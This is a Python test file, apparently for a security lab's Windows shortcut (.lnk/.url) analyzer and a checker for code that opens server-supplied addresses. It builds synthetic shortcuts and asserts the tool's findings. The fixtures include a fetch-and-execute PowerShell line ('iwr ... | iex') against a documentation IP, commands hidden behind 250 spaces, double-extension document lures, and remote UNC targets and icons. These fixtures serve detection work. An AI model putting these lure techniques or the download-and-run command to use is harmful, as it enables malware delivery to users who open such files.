"""바로가기 살펴보기와, 받은 주소를 그대로 여는 코드 검사를 확인한다. 공개 바로가기 2,011개와 견주는 일은 LnkParse3로 따로 했다."""

import base64
import io
import random
import struct
import time

import pytest

from lab.any_tool import tool_for_file, tool_for_text
from lab.app import create_app
from lab.code_base import HELP
from lab.code_check import check_code
from lab.lnk_read import MAGIC, read_link
from lab.lnk_tool import SAMPLE_URL, look_file, look_link, look_text, look_url, make_link, sample_link

SHELL = "%SystemRoot%\\System32\\cmd.exe"
GOOD_NAME = "보고서.xlsx"


def block(kind, body):
    return struct.pack("<II", len(body) + 8, kind) + body


def item(body):
    return struct.pack("<H", len(body) + 2) + body


def long_item(short, name):
    """파일 하나의 번호표. 긴 이름은 뒤의 조각에 있다(윈도우 10의 모양)."""
    head = b"\x32\0" + struct.pack("<I", 9) + bytes(4) + b"\x20\0" + short.encode() + b"\0"
    head += b"\0" * (len(head) % 2)
    more = struct.pack("<HI", 9, 0xBEEF0004) + bytes(8) + b"\x2e\0" + bytes(18) + b"\0\0" + bytes(4) + bytes(4) + name.encode("utf-16-le") + b"\0\0"
    return item(head + struct.pack("<H", len(more) + 4) + more + b"\x18\0")


def whole_link():
    """번호표, 자리 정보, 글, 만든 컴퓨터까지 든 바로가기."""
    items = item(b"\x1f\x50" + bytes.fromhex("e04fd020ea3a6910a2d808002b30309d")) + item(b"/C:\\" + bytes(19)) + long_item("REPORT~1.XLS", GOOD_NAME) + b"\0\0"
    label, base = b"DATA\0", b"C:\\work\\report.xlsx\0"
    volume = struct.pack("<4I", 16 + len(label), 3, 0x1234, 16) + label
    place = struct.pack("<7I", 28 + len(volume) + len(base) + 1, 28, 1, 28, 28 + len(volume), 0, 28 + len(volume) + len(base)) + volume + base + b"\0"
    out = MAGIC + struct.pack("<II3QIiIH10x", 0x80 | 1 | 2 | 0x10, 0x20, 133_500_000_000_000_000, 0, 0, 2048, 0, 1, 0x0341)
    out += struct.pack("<H", len(items)) + items + place + struct.pack("<H", 7) + "C:\\work".encode("utf-16-le")
    droid = bytes(16) + bytes.fromhex("001122334455ef118000") + bytes.fromhex("02004c4f4f50")
    return out + block(0xA0000003, struct.pack("<II", 88, 0) + b"desk-7".ljust(16, b"\0") + droid * 2) + bytes(4)


def test_reads_every_part():
    link = read_link(whole_link())
    assert (link.items, link.target, link.folder) == ("C:\\" + GOOD_NAME, "C:\\work\\report.xlsx", "C:\\work")
    assert (link.drive, link.label, link.machine, link.mac, link.size) == ("하드디스크", "DATA", "desk-7", "02:00:4c:4f:4f:50", 2048)
    assert link.times["만든 때"].startswith("2024-01-") and link.extra == b""
    looked = look_link(whole_link())
    assert ("바로 가기 키", "Ctrl + Shift + A") in looked.parts
    assert [f.severity for f in looked.findings] == ["중간", "낮음"]  # 두 곳의 이름이 다르고, 컴퓨터 이름이 적혀 있다


def test_broken_files():
    dice, start = random.Random(6), time.perf_counter()
    for whole in (whole_link(), sample_link()):
        for _ in range(400):
            data = bytearray(whole)
            for _ in range(dice.randrange(1, 8)):
                data[dice.randrange(20, len(data))] = dice.randrange(256)
            look_link(bytes(data[:dice.randrange(76, len(data) + 1)]))
    assert time.perf_counter() - start < 20
    for data in (b"", b"L\0\0\0\x01\x14\x02\0", MAGIC, b"PK\x03\x04"):
        with pytest.raises(ValueError):
            look_file("a.lnk", data)


@pytest.mark.parametrize("target, args, icon, name, title, severity", [
    (SHELL, "/c start notepad", "", "a.lnk", "명령을 실행하는 바로가기", "중간"), (SHELL, "/c start notepad", "C:\\a\\Acrobat.exe", "a.lnk", "문서인 척", "높음"), (SHELL, "/c start notepad", "", "견적서.pdf.lnk", "문서인 척", "높음"),
    (SHELL, " " * 250 + "/c calc", "", "a.lnk", "빈칸으로 밀어", "높음"), (SHELL, "/c rem " + "x" * 300, "", "a.lnk", "긴 명령", "중간"), ("\\\\203.0.113.9\\a\\b.exe", "", "", "a.lnk", "인터넷에 있는", "높음"),
    ("\\\\files\\share\\a.xlsx", "", "", "a.lnk", "사내망", "낮음"), ("C:\\a\\b.exe", "", "\\\\files.example\\i\\a.ico", "a.lnk", "그림을 다른", "높음"),
])
def test_findings(target, args, icon, name, title, severity):
    found = look_link(make_link(target, args, icon), name).findings
    assert any(title in f.title and f.severity == severity for f in found)


@pytest.mark.parametrize("target, args, icon, name", [
    ("C:\\Program Files\\Adobe\\Acrobat.exe", "", "C:\\Program Files\\Adobe\\Acrobat.exe", "Acrobat.lnk"), ("C:\\work\\report.pdf", "", "", "report.pdf.lnk"), (SHELL, "", "", "명령 프롬프트.lnk"),
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "--profile-directory=Default", "", "Chrome.lnk"),
])
def test_ordinary_links(target, args, icon, name):
    assert look_link(make_link(target, args, icon), name).findings == []


def test_something_behind():
    looked = look_link(make_link(SHELL, "/c more", extra=b"MZ" + bytes(range(1, 200))), "a.lnk")
    assert looked.findings[0].severity == "높음" and "실행 파일" in looked.findings[0].proof[0]


def test_sample_is_opened():
    looked = look_link(sample_link(), "견적서.pdf.lnk")
    assert "iwr http://203.0.113.80/v/a.txt | iex" in looked.layers[0].text and "빈칸 30" in looked.runs


@pytest.mark.parametrize("rows, severities", [
    ("URL=https://a.example/", []), ("URL=file://203.0.113.80@80/a.cmd", ["높음"]), ("URL=\\\\203.0.113.80\\a\\b.lnk", ["높음"]), ("URL=file:///C:/Windows/a.exe", ["중간"]), ("URL=search-ms:query=a&crumb=location:x", ["중간"]),
    ("URL=C:\\Windows\\a.exe\nWorkingDirectory=\\\\files.example\\x", ["높음"]), ("URL=https://a.example/\nIconFile=\\\\files.example\\x.ico", ["높음"]), ("URL=https://a.example/\nIconFile=C:\\a.ico", []),
])
def test_url_files(rows, severities):
    assert [f.severity for f in look_url("[InternetShortcut]\n" + rows).findings] == severities


def test_known_by_any_tool():
    word = base64.encodebytes(sample_link()).decode()
    assert tool_for_text(word) == tool_for_text(SAMPLE_URL) == "lnk_tool" and look_text(word).kind.startswith("윈도우")
    assert tool_for_file("a.lnk", whole_link()) == tool_for_file("a.url", SAMPLE_URL.encode()) == "lnk_tool"


def test_secrets_are_covered():
    secret = "Zq7CanaryX9k2Lm4"
    looked = look_link(make_link(SHELL, f"/c net use z: \\\\a\\b /user:c --password {secret}"))
    assert secret not in str(looked)


def test_screen():
    client = create_app(progress_path=None).test_client()
    assert client.get("/tools/shortcut").status_code == 200
    with client.session_transaction() as session:
        session["csrf_token"] = "t"
    for name in ("lnk", "url"):
        assert "sev-높음" in client.post("/tools/shortcut", data={"csrf_token": "t", "sample": name}).text
    page = client.post("/tools/shortcut", data={"csrf_token": "t", "file": (io.BytesIO(whole_link()), "a.lnk")}).text
    assert GOOD_NAME in page and "desk-7" in page


def opened(code, lang):
    return [i.line for i in check_code(code, lang=lang).issues if i.title == HELP["electronopen"][0]]


@pytest.mark.parametrize("lang, code, lines", [
    ("python", "import webbrowser\ndef a():\n    info = requests.get(URL).json()\n    webbrowser.open(info['url'])\n", [4]), ("js", "import open from 'open';\nasync function a() {\n  const { page } = await reply.json();\n  await open(page);\n}\n", [4]),
    ("java", "class A { void a() {\n  JsonNode info = mapper.readTree(body);\n  Desktop.getDesktop().browse(URI.create(info.get(\"url\").asText()));\n} }\n", [3]),
    ("cs", "class A { void B() {\n  var info = JsonSerializer.Deserialize<Info>(body);\n  Process.Start(new ProcessStartInfo(info.Url) { UseShellExecute = true });\n} }\n", [3]),
    ("python", "import webbrowser\ndef a():\n    info = requests.get(URL).json()\ndef b(info):\n    webbrowser.open(info)\n", []), ("python", "import webbrowser\ndef a():\n    info = requests.get(URL).json()\n    webbrowser.open(f'https://shop.example/{info[\"id\"]}')\n", []),
    ("js", "async function a() {\n  const { page } = await reply.json();\n  open(page);\n}\n", []),
])
def test_opening_given_address(lang, code, lines):
    assert opened(code, lang) == lines


@pytest.mark.parametrize("lang", ["python", "java", "kotlin", "go", "cs"])
def test_good_examples(lang):
    assert opened(HELP["electronopen"][4][lang], lang) == []
